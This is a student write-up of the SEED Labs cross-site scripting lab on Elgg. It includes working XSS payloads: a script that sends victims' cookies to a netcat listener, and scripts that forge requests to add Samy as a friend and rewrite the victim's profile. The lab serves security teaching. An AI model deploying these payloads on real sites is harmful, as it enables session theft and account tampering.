# Cross-Site Scripting (XSS) Attack Lab

Cross-site scripting (XSS) is a common type of vulnerability in web applications, it allows attackers to inject malicious code into victim’s web browser, making possible to steal victim’s credentials.

 XSS vulnerabilities are exploited to bypass the access control policies (like _same origin policy_). 

The [seedlab](https://seedsecuritylabs.org/Labs_20.04/Files/Web_XSS_Elgg/Web_XSS_Elgg.pdf) utilizes `Elgg`, a open-source web application for social network.

The passwords of the accounts present in the lab are given:

![Name-Password Table](imgs/user_info.png)

## Task 1: Posting a Malicious Message to Display an Alert Window

The objective of this task is to embed a JavaScript program in an Elgg profile, such that when another user views the profile, the JavaScript program will be executed and an alert window will be displayed.

Using the profile "Samy", a brief script is written in the "Brief description" section of the "Edit profile" page: `<script>alert('XSS');</script>`

![Task 1-1](imgs/task1.1.png)

After saving this change, any user who views Samy's profile will see the alert window:

![Task 1-2](imgs/task1.2.png)

## Task 2: Posting a Malicious Message to Display Cookies

The embedded Javascript program for this task has the goal of: when another user views your profile, the user’s cookies will be displayed in the alert window.

To tackle this challenge, a small change has to be made from the previous script: `<script>alert(document.cookie);</script>`.

![Task 2-1](imgs/task2.1.png)

Instead of a message, the `cookie` property of `document`, the object representing the web page, will be displayed.


![Task 2-2](imgs/task2.2.png)

## Task 3: Stealing Cookies from the Victim’s Machine

 In this task, the attacker wants the JavaScript code to send the cookies to himself, since that in the previous task, only the user would have seen the cookies.
 To achieve this, the malicious JavaScript code needs to send an HTTP request to the attacker, with the cookies appended to the request.

 For this task, the malicious JavaScript uses `document.write()` to insert an `<img>` tag whose 'src' points to the attacker's IP and port, appending the URL-encoded `document.cookie`.

`<script>document.write('<img src=http://0.0.0.0:5555?c=' + escape(document.cookie) + ' >');</script>`
 
![Task 3-1](imgs/task3.1.png)
 
 When the browser tries to load the image, it automatically sends an `HTTP GET` request containing the cookies to the attacker, who listens on port `5555` using `netcat (ncat -lknv 5555)` to capture them.

 'netcat' running with the '-l' option becomes a TCP server that listens for a connection on the specified port.
 The '-nv' option is used to have 'ncv give more verbose output. 
 The '-k' option means when a connection is completed, listen for another one.

![Task 3-2](imgs/task3.2.png)

## Next tasks:

The next tasks of the lab are designed for performing an attack similar to what Samy did to MySpace in 2005 (i.e. the Samy
Worm). 

The objective, divided in different steps, is to write an XSS worm that adds Samy as a friend to any other user that visits Samy’s page.


## Task 4: Becoming the Victim’s Friend

In this task the objective is to write a malicious JavaScript program that forges HTTP requests directly from
the victim’s browser, without the intervention of the attacker. 

The objective of the attack is to add Samy as a friend to the victim.

The first step is to observe the HTTP request for a legitimate action of adding a friend, by performing this action, the following `HTTP GET` request can be observed:

![Task 4-1](imgs/task4.1.png)

By inspecting it, it is understandable that:
* The path is `/action/friends/add`
* The parameters needed are:
  * `friend`
  * `elgg_ts`
  * `elgg_token`

  The friend request was done with account Boby adding Samy as a friend, so the value `friend=59`, is the friend code for Samy.

`<script type = "text/javascript">
   window.onload = function() {
   var Ajax=null;

   var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
   var token="&__elgg_token="+elgg.security.token.__elgg_token;

   //Construct the HTTP request to add Samy as a friend.
   var sendurl = "/action/friends/add?friend=59"+ts+token+ts+token;

   //Create and send Ajax request to add friend
   Ajax=new XMLHttpRequest();
   Ajax.open("GET", sendurl, true);
   Ajax.send();
   }
</script>`

The script is placed in the "About me" field in Samy's profile page (using the "text mode": "Edit HTML").

Then, using Alice's profile (without any friends), and visiting the profile page of Samy, Samy is added as a friend of Alice.

![Task 4-2](imgs/task4.2.png)

### Task questions
1. `var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;` and `var token="&__elgg_token="+elgg.security.token.__elgg_token;` are needed because they obtein the two session variables, respectively `elgg_ts` and `elgg_token`, that are parameters needed in the `GET` request; without them the attack would not work.
2. The "editor mode", for the field "About me", adds extra HTML code to the
text typed into the field, precisely keeps what is written in a HTML `<p>` element. If only this mode was available, the script would have been treated as text, since is in the `<p>` element and would be shown in the Samy's profile page, and not executed.

## Task5: Modifying the Victim’s Profile

The objective of this task is to modify the victim’s profile when the victim visits Samy’s page; specifically the victim’s "AboutMe" field.

The first step is to analyze the traffic generated for a Edit profile request, the handling is done with a `POST` request:

![Task 5-1](imgs/task5.1.png)

In order to perform the task, the script is:

`<script type="text/javascript">
window.onload = function(){
  //JavaScript code to access user name,user guid, Time Stamp __elgg_ts
  //and Security Token __elgg_token
  var userName="&name="+elgg.session.user.name;
  var guid="&guid="+elgg.session.user.guid;
  var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
  var token="&__elgg_token="+elgg.security.token.__elgg_token;
  //Construct the content of your url.
  var content=userName+guid+ts+token+"&description=I<3Samy";
  var samyGuid=59;
  var sendurl="action/profile/edit";
  if(elgg.session.user.guid!=samyGuid)
  {
    //Create and send Ajax request to modify profile
    var Ajax=null;
    Ajax=new XMLHttpRequest();
    Ajax.open("POST",sendurl,true);
    Ajax.setRequestHeader("Content-Type",
                          "application/x-www-form-urlencoded");
    Ajax.send(content);
  }
}
</script>`

